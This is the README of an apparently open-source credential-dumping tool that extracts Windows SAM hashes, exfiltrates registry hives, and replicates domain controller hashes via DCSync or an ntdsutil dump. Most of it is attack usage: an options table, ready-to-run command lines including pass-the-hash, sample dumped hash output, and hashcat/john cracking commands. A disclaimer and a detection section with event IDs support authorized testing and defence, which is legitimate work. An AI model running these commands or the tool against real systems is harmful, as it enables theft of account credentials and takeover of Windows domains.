# RemoteHive

**Remote SAM/NTDS hash dumper — impacket-style, from Linux to Windows.**

RemoteHive is the network equivalent of [RawHive](https://github.com/nmht3t/RawHive) (a Cobalt
Strike BOF that dumps raw registry hives through raw NTFS parsing): instead of running code on
the target, you point it at a Windows box where you already hold **local-administrator
credentials** (password *or* NTLM hash — pass-the-hash), and it pulls the local account hashes
out of the SAM over the network, exfiltrates the raw hives for offline analysis — or, when the
target is a **domain controller**, replicates the whole domain's hashes out of `ntds.dit`
with `-dc` (DCSync via MS-DRSR, Kerberos keys included).

> **Authorized use only.** This tool is intended for penetration testing engagements with a
> signed scope, CTF/lab machines, and security research. Attacking systems you are not
> authorized to test is illegal in most jurisdictions. You are responsible for compliance
> with the laws that apply to you.

## How it works

```
Kali                             Windows target (needs local-admin creds)
─────────────────────────────────────────────────────────────────────────
1. SMB 445 + NTLM/Kerberos auth  ──► session (password or NT hash)
2. SCMR (svcctl pipe)             ──► ensure RemoteRegistry service runs
                                     (starts it if stopped, temporarily
                                      enables it if disabled, restores
                                      original state on exit)
3a. DEFAULT MODE
    MS-RRP (winreg pipe) reads    ──► bootkey from the live SYSTEM hive
    BaseRegSaveKey                ──► SAM hive -> %SystemRoot%\Temp\<rand>.tmp
    SMB download via ADMIN$/C$    ◄── (remote temp file deleted right after)

3b. HIVE MODE (--save-hives)
    BaseRegSaveKey                ──► SAM + SYSTEM + SECURITY hives
    SMB download via ADMIN$/C$    ◄── raw hive files kept on your disk
    (SECURITY = LSA secrets / cached creds for offline analysis)

3c. DC MODE (-dc, target = domain controller) — DCSync
    SAMR (\pipe\samr)             ──► enumerate domain users + SIDs
    DRSUAPI (TCP, via EPM/135)    ──► DRSGetNCChanges per user (EXOP_REPL_OBJ)
    ◄── NT/LM hashes + Kerberos keys + cleartext, decrypted with the
        replication session key — no RemoteRegistry, no files touched

3d. DC FILE MODE (--ntds, target = domain controller)
    temporary service via SCMR     ──► ntdsutil IFM dump (runs on the target!)
    SMB download via ADMIN$        ◄── ntds.dit + SYSTEM (+ SECURITY)
    (remote temp tree deleted afterwards; files kept with --save-hives DIR)
    offline: ESE datatable walk → PEK decrypted with the SYSTEM bootkey →
    per-RID DES → NT/LM hashes + Kerberos keys + cleartext

4. Local parsing + decryption
    bootkey -> hashedBootKey (RC4 or AES variant) -> per-RID DES -> LM/NT hashes
```

Why the SAM goes through `BaseRegSaveKey` instead of plain registry reads:
modern Windows denies SAM/SECURITY value reads to *network* registry clients
(`rpc_s_access_denied`, even for built-in Administrator) — only the SYSTEM
hive is readable remotely. The save is performed by the RemoteRegistry
service itself (running as SYSTEM), which is the same flow impacket's
secretsdump uses.
* Handles **old-style (RC4/DES)** SAM encryption and the **new-style AES** variant
  (Windows 10 1607+ / Server 2016+), including the `hashedBootKey` checksum verification.
* Restores the RemoteRegistry service to its original state (stopped/disabled) when finished.

## Install (Kali / any Linux / macOS)

```bash
sudo apt install python3-impacket     # or: python3 -m pip install impacket
git clone <this repo> && cd remotehive
chmod +x remotehive.py
./remotehive.py --help
```

Requirements: Python 3.8+, [impacket](https://github.com/fortra/impacket) (pulls in
pycryptodomex). That's it — single file, no other dependencies.

**Tested against impacket 0.10.0 (2022, apt-era) and 0.13.1 (current)** — the tool
carries its own registry-hive parser and supplemental-credentials parser, so it does
not depend on version-specific impacket helpers. The impacket surface it uses
(SMB, DCE/RPC over named pipes, MS-RRP, SCMR, SAMR, DRSUAPI, EPM) has been stable
across those releases.

## Usage

```text
./remotehive.py <target> -u <user> [-p <password> | --hashes <LM:NT>] [options]
```

| Option | Meaning |
|---|---|
| `-u USER` | username (local or `-d DOMAIN\USER`) |
| `-p PASSWORD` | password (prompted if neither `-p` nor `--hashes` given) |
| `--hashes LM:NT` | pass-the-hash; a bare NT hash works too (`--hashes :31d6...`) |
| `-d DOMAIN` | domain for the account / Kerberos realm |
| `-k`, `--dc-ip` | Kerberos authentication instead of NTLM |
| `--port` | SMB port (default 445) |
| `--save-hives DIR` | RawHive-style mode: exfiltrate raw SAM/SYSTEM/SECURITY hives |
| `--no-parse` | with `--save-hives`: just download hives, skip parsing |
| `-dc` | target is a DC: dump all domain hashes from ntds.dit via DRSUAPI replication (Kerberos keys included) |
| `--ntds` | DC file method: `ntdsutil` IFM dump + offline decryption (executes a command on the target — avoids replication events; add `--save-hives DIR` to keep the raw files) |
| `--ntds-file FILE` | offline mode: parse a local ntds.dit (with `--sys-file`/`--bootkey`) |
| `--history` | also decrypt password history (new-style/AES SAMs) |
| `--all` | include accounts with no stored hash material |
| `-o FILE` | write pwdump-format lines to a file |
| `--sam-file/--sys-file/--bootkey` | offline mode for hives you already have |

### Examples

```bash
# password auth
./remotehive.py 10.10.10.5 -u administrator -p 'Passw0rd!'

# pass-the-hash (crack or reuse)
./remotehive.py 10.10.10.5 -u administrator --hashes :fc525c9683e8fe067095ba2ddc971889

# domain user via Kerberos
./remotehive.py ws01.corp.local -u jdoe -p 'Pass' -d corp.local -k --dc-ip 10.10.10.10

# domain controller: all domain hashes out of ntds.dit (DCSync)
./remotehive.py dc01.corp.local -u domadmin -p 'Pass' -d corp -dc -o domain.txt

# same result, file method: ntdsutil IFM + offline decrypt (no replication events)
./remotehive.py dc01.corp.local -u domadmin -p 'Pass' --ntds --save-hives loot -o domain.txt

# parse an ntds.dit you already have (VSS/agent/disk image)
./remotehive.py --ntds-file loot/ntds.dit --sys-file loot/SYSTEM.hive

# exfiltrate raw hives like RawHive does, keep them for offline work
./remotehive.py 10.10.10.5 -u admin -p 'Pass' --save-hives ./loot

# same, but don't even parse locally
./remotehive.py 10.10.10.5 -u admin -p 'Pass' --save-hives ./loot --no-parse

# offline: parse hives obtained by other means
./remotehive.py --sam-file loot/10.10.10.5_sam.hive --sys-file loot/10.10.10.5_system.hive
```

### Sample output

```text
[*] Target: 10.10.10.5   OS: Windows 10 (19045)   Name: WS01
[*] Authenticated as: (local)\administrator
[*] RemoteRegistry service is already running.
[*] Bootkey: 0x3987c2a4f5e1d0b3...
[*] Retrieving SAM data (live over MS-RRP, no disk writes)...
[*] Computer SID: S-1-5-21-3499055307-2234567890-1234567890

User                     RID    Status     NT Hash                            Pwd Last Set
------------------------------------------------------------------------------------------
Administrator            500    enabled    0cb6948805f797bf2a82807973b89537   2025-11-02 10:14
Guest                    501    disabled   -/nohash                           -
jdoe                     1010   enabled    5c3f1e19a8b7d6c5e4f3a2b1c0d9e8f7   2025-09-18 08:01
WS01$                    1001   enabled/machine 3fa2b1c0d9e8f7a6b5c4d3e2f1a0b9  2025-10-30 17:22

[+] 3 account(s). Pwdump lines (hashcat -m 1000 / john --format=NT):
  Administrator:500:aad3b435b51404eeaad3b435b51404ee:0cb6948805f797bf2a82807973b89537:::
  ...
```

Crack the output with the usual tooling:

```bash
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt
john --format=NT hashes.txt
# LM column: -m 5000 (usually aad3b435... = not stored)
```

## Requirements on the target

* SAM / hive modes: an account with **local administrator** privileges on the target.
  Note: for *local* accounts other than the built-in Administrator, Windows UAC strips
  admin rights from network logons unless `LocalAccountTokenFilterPolicy=1` is set on
  the target — use the built-in Administrator or a domain admin account instead.
* `-dc`: an account with **directory replication rights** on the DC (Domain Admin
  by default, or any account delegated `Replicating Directory Changes` +
  `Replicating Directory Changes All`). Local-admin on the DC box itself is not needed.
* The **RemoteRegistry** service for SAM/hive modes (started/enabled automatically and
  restored afterwards). Writable `ADMIN$` (or `C$`) share and `%SystemRoot%\Temp` to
  move the saved hives off the box. DCSync mode needs none of this.

## Detection / OPSEC notes (for both red and blue teams)

* Both modes call `BaseRegSaveKey`, which drops a short-lived temp file under
  `%SystemRoot%\Temp` (deleted after download) — watch for EDR/audit events on registry
  save and new `.tmp` files there.
* Registry-access auditing sees the bootkey reads on `HKLM\SYSTEM` (Event ID 4656/4663)
  and 4624 type 3 logons; service control events fire if RemoteRegistry had to be
  started (7045/7036 + 1102 when re-disabled).
* Hive mode additionally pulls ~13 MB+ of hive data over SMB — trivially visible to
  network monitoring.
* `-dc` DCSync leaves directory-replication audit events (Event ID 4662 with the
  replication GUIDs) — the classic blue-team tripwire.
* `--ntds` is the opposite trade-off: no replication events, but it creates a
  temporary service running `ntdsutil` (Event ID 7045 + process creation on the
  DC) and moves the multi-MB database over SMB.
* SAM/hive/-dc modes never execute code on the target; `--ntds` is the only one
  that does (clearly marked).


The test suite builds synthetic SAM data and *real registry hive files* (regf/hbin/nk/vk cells)
and round-trips them through the full parser and crypto, cross-checking key derivation against
impacket itself — no Windows machine required.

## Credits & license

* Technique and SAM structures ported from [impacket](https://github.com/fortra/impacket)'s
  `secretsdump.py` (Alberto Solino / Fortra) and classic SAM research
  ([moyix](https://moyix.blogspot.com/2008/02/syskey-and-sam.html),
  [beginningtoseethelight](https://web.archive.org/web/20190717124313/http://www.beginningtoseethelight.org/ntsecurity/index.htm),
  [chntpw](https://github.com/rescatux/chntpw)).
* Raw-hive exfiltration concept inspired by [RawHive](https://github.com/nmht3t/RawHive) by @nmht3t.
* Released under the MIT license. Use responsibly.
